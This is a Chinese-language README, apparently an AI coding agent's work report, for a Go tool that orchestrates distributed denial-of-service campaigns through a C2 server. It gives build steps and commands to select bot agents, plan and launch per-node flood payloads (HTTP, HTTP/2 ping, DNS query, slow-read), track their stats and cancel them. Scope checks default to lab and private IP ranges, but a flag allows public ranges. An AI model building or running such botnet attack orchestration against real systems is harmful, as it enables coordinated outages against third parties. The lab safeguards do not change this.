# DDoS 批量战役编排原型（`cmd/ddoscampaign`）

## 用途与边界

`ddoscampaign` 解决 C2 一次只能下发单个 `target_selector` 的编排问题：

1. 只读 `GET /api/v1/agents` 选择在线 Agent（全部，或按 agent-id / 前缀 / arch / label 过滤并限制子集大小）。
2. `plan` / `dry-run` 生成 **每节点攻击 payload、任务 ID、开始时间** 的 JSON/表格计划，不创建任务。
3. `launch --yes` 为每个选中 Agent 创建一条 `type=attack` 任务（`target_selector=agent_id`），把 campaign id、节点 task id、payload、提交状态保存到 `campaigns/<name>.json`。
4. `status` 按记录的 task id 查询并汇总成功/失败/进行中/取消/过期/查询失败，聚合 `attempts/sent/bytes/errors` 并列出失败节点；`status --watch` 可轮询至终态。
5. `cancel --yes` 调用 `POST /api/v1/tasks/{id}/cancel`，把取消结果写回本地记录。

本工具自身不打开攻击 socket，也不内置任何目标；只操作 C2 任务 API。所有实际执行仍由现有 Agent 的 `attack` 任务完成。

## 构建与测试

```powershell
$env:GOROOT='Y:\do\.tools\go'
$env:GOPATH='Y:\do\.tools\gopath'
$env:GOCACHE='Y:\do\.tools\gocache'
$env:GOPROXY='https://goproxy.cn,direct'
$env:GOTOOLCHAIN='local'
Set-Location 'Y:\do\atomic-lab'

& "$env:GOROOT\bin\go.exe" build -o .\bin\ddoscampaign.exe .\cmd\ddoscampaign
& "$env:GOROOT\bin\go.exe" test .\internal\campaign .\cmd\ddoscampaign -count=1
```

测试只使用 `httptest` mock C2，不启动真实 C2、不向真实目标发包。

## API/凭据解析

优先级：命令参数 > 环境变量 > `--credentials` 文件（默认 `lab-credentials.txt`）。

| 项 | 参数 | 环境变量 | 凭据文件 key |
|---|---|---|---|
| API base | `--api-base` | `ATOMIC_C2_API_BASE` / `ATOMIC_API_BASE` | `api.base_url` |
| Bearer token | `--token` | `ATOMIC_C2_API_TOKEN` / `ATOMIC_API_TOKEN` | `api.token` |

```powershell
# 推荐：不把 token 写进命令行历史
$env:ATOMIC_C2_API_TOKEN = '<token>'
.\bin\ddoscampaign.exe agents

# 或直接读取 lab-credentials.txt 中的 api.base_url / api.token
.\bin\ddoscampaign.exe agents --credentials .\lab-credentials.txt
```

Token 不会写入 campaign 记录、JSON 输出、错误消息或文档。C2 API 使用 HTTPS 时：

- `--ca-file <pem>`：用指定 PEM CA 校验。
- 未给 CA 时，仅对**字面量** `127.0.0.1` / `::1` 的本地实验自签证书跳过校验；其它主机正常校验证书。
- 客户端显式禁用环境代理，且拒绝 HTTP 重定向。

## 常用命令

### 1. 查看/筛选在线 Agent

```powershell
.\bin\ddoscampaign.exe agents --output table
.\bin\ddoscampaign.exe agents --agent-prefix lab- --arch amd64 --max-agents 4
.\bin\ddoscampaign.exe agents --agent-id agent-a,agent-b --output json
```

只返回 `online=true` 的 Agent，按 `agent_id` 排序；`--max-agents` 在排序后截取确定性子集。
同字段多值 OR，不同字段 AND。

### 2. Plan / dry-run（绝不下发任务）

```powershell
.\bin\ddoscampaign.exe plan --name lab-http `
  --vector http --url http://127.0.0.1:8080/ `
  --allowed-cidr 127.0.0.0/8 `
  --agent-prefix lab- --arch amd64 --max-agents 4 `
  --rate 100 --concurrency 4 --duration-sec 10 --max-requests 1000 --timeout-ms 3000 `
  --start-at 2030-01-01T12:00:00+08:00 --output json
```

`plan` 与 `dry-run` 等价，只读 Agent 列表并输出计划。JSON 计划包含：

- campaign id/name、向量、统一 `start_at`、API 调度说明；
- `node_count`、每个节点的 `agent_id/arch/task_id/start_at/payload`；
- 每节点 payload 均含 `vector`、`urls` 或 `targets`、`allowed_cidrs`、`rate`、`concurrency`、`duration_sec`、`max_requests`、`timeout_ms` 等。

向量相关选项通过 `--attack-options` JSON 传入，例如：

```powershell
--vector h2-ping --url http://127.0.0.1:8080/ --attack-options '{"h2_mode":"h2c-prior"}'
--vector dnsq --target 10.0.0.5:53 --attack-options '{"dns_suffix":"lab.example","edns0":true}'
```

`--attack-options` 不能覆盖核心保留字段（`vector/targets/urls/allowed_cidrs/protected_ips/rate/concurrency/duration_sec/max_requests/timeout_ms/start_at/campaign_id`）。

### 3. Launch（需要 `--yes`）

```powershell
.\bin\ddoscampaign.exe launch --name lab-http --yes `
  --vector http --url http://127.0.0.1:8080/ `
  --allowed-cidr 127.0.0.0/8 --agent-prefix lab- --max-agents 4 `
  --rate 100 --concurrency 4 --duration-sec 10 --max-requests 1000

# 仅预览，不 POST：
.\bin\ddoscampaign.exe launch --name lab-http --dry-run ...
```

- 未给 `--yes` 且不是 `--dry-run`：直接拒绝，不访问 POST。
- `campaigns/<name>.json` 已存在：拒绝覆盖，避免误重复下发。
- 每个节点 POST `/api/v1/tasks`：

```json
{
  "id": "task-<campaign-id>-001-<hash8>",
  "type": "attack",
  "priority": 0,
  "target_selector": "<agent-id>",
  "payload": { "vector": "http", "urls": ["http://127.0.0.1:8080/"],
               "allowed_cidrs": ["127.0.0.0/8"], "rate": 100,
               "concurrency": 4, "duration_sec": 10,
               "max_requests": 1000, "timeout_ms": 3000 }
}
```

- `--campaign-id` 可固定 campaign id（限制 `[A-Za-z0-9._-]`，≤96 字符）；否则自动生成 `name-UTC时间-随机`。
- `--dispatch-concurrency` 默认 1（顺序 POST），可设 1..32。部分 POST 失败时仍保存已成功/失败的节点记录，并返回错误。
- 记录文件不包含 token；API base 仅作审计信息保存。
- 记录在整轮 POST 收集完后统一落盘；若进程在 POST 中途被强杀，可能已有 C2 任务但本地记录未完整。可用显式 `--campaign-id` 生成确定性的 task id 便于人工对账，或减小每批 `--max-agents`。C2 自带 API 限流，较高的 `--dispatch-concurrency` 可能收到 429/提交失败并如实记入节点错误。

### 4. Status

```powershell
.\bin\ddoscampaign.exe status --name lab-http --output table
.\bin\ddoscampaign.exe status --name lab-http --output json
.\bin\ddoscampaign.exe status --name lab-http --watch --interval 2s
```

逐个 GET `/api/v1/tasks/{id}`：

- 汇总 `succeeded/failed/in_progress/cancelled/expired/needs_reconcile/query_errors/unknown`；
- 从任务结果 `{"stats":{...}}` 解析并累加 `attempts/sent/bytes/errors`（仅统计成功解析到 stats 的节点，记 `nodes_with_stats`）；
- 失败、过期、`needs_reconcile`、查询失败或未知状态进入 `failed_nodes`；表格输出额外打印 `FAILED/ATTENTION` 列表；
- 查询某个 task 失败不会中断其它节点统计。

### 5. Cancel

```powershell
.\bin\ddoscampaign.exe cancel --name lab-http --yes
```

逐节点 POST `/api/v1/tasks/{id}/cancel`：

- 成功取消：节点状态写为 API 返回的 state（通常 `cancelled`），记录 `cancelled_at`；
- API 返回 409（任务已终态）：标记 `skipped_terminal`；
- 其它错误标记 `failed` 并使命令返回非零；
- 无论部分失败，取消结果都会写回 `campaigns/<name>.json`。

## 时间同步与标签限制（重要）

### `start_at` 仅客户端等待

查过 `internal/api/api.go` 的 `createTaskRequest` 和 `internal/agent/postexploit.go` 的 `attack` payload：

- **C2 API 没有 `start_at` 字段**；任务创建后立即持久化，Agent 在线时立即被 lease/push，离线时待上线后领取；
- **Agent `attack` 任务也不解析 `start_at`**。

因此 `ddoscampaign launch --start-at ...` 的行为是：

1. 先在**本机时钟**等到 `start_at`；
2. 然后按 `--dispatch-concurrency` 依次/并发 POST 各节点任务。

局限：

- 精度受控制机时钟精度、NTP 偏差、网络 RTT 和逐任务 POST 串行时间影响（顺序模式下后面节点启动更晚）。
- C2/Agent 不会在服务端延迟执行；如果 API 未来加入 `start_at`，应改用服务端字段而不是客户端等待。
- `plan`/`dry-run` 只把该统一时间写入计划和记录，不产生任何等待或网络任务。

### 当前 Agent API 不返回标签

当前 `internal/api/api.go` 的 `agentDTO` 只返回 `agent_id/enroll_id/arch/os/kernel/agent_version/source_ip/state/last_seen/online`，**没有 `labels` 或 `tags`**（尽管 store 表内有 labels 列）。
客户端已兼容解析可选的 `labels`（JSON 对象或字符串化对象）和 `tags`（字符串数组），`--tag key=value` / `--tag key` 会在字段存在时生效；连接当前服务端时标签字段缺失，带 `--tag` 的筛选预计匹配 0 个节点并报“no online agents selected”。若要完整使用标签筛选，需后续让 Agent 列表 API 暴露该字段（本任务未改 API）。

## Scope 安全阀

- `--allowed-cidr` 必填；所有 URL host 和 `IP:port` 目标必须是 **IP 字面量**，且命中显式 allowed CIDR、不在 protected IP 列表；拒绝 DNS 名、URL userinfo 和非 IP 目标。
- 默认只允许 lab/private/link-local/shared/loopback/文档保留段（含 `127.0.0.0/8`、RFC1918、`169.254.0.0/16`、`100.64.0.0/10`、`fc00::/7`、`fe80::/10`、`2001:db8::/32` 等）。
- 若确需显式允许公网范围，必须同时传 `--allow-public-cidr`；代码中仍无任何内置目标。
- URL 类向量只能配 `--url`，非 URL 向量只能配 `--target`；HTTP/2 全组 URL 必须同 scheme 且与 `h2_mode` 一致；slowread 仅接受 `http://`。
- 节点数上限 1000（与 API ListAgents 上限一致）；每节点 rate/concurrency/duration/max_requests/timeout/priority 均做上限校验。

## 文件布局

```text
cmd/ddoscampaign/main.go          CLI、凭据解析、输出、launch/status/cancel 编排
cmd/ddoscampaign/main_test.go     httptest mock C2 的 CLI 端到端测试
internal/campaign/
  types.go         Agent/Task/Plan记录/状态统计结构
  credentials.go   lab-credentials.txt 解析
  client.go        Bearer API 客户端（TLS/无代理/无重定向/错误解析）
  select.go        在线 Agent 过滤、前缀/arch/标签、排序与子集
  plan.go          Scope 校验、payload 构造、task id/start_at
  store.go         campaigns/<name>.json 写入/读取
  status.go        task 状态分类、失败节点、stats 聚合
  *_test.go       选择/计划/越界/统计/API 交互单测
DDoS-CAMPAIGN-REPORT.md           本说明
```

本轮未修改 `internal/stress`、`internal/agent` 或 dashboard；仅新增 `cmd/ddoscampaign`、`internal/campaign` 与本文档。
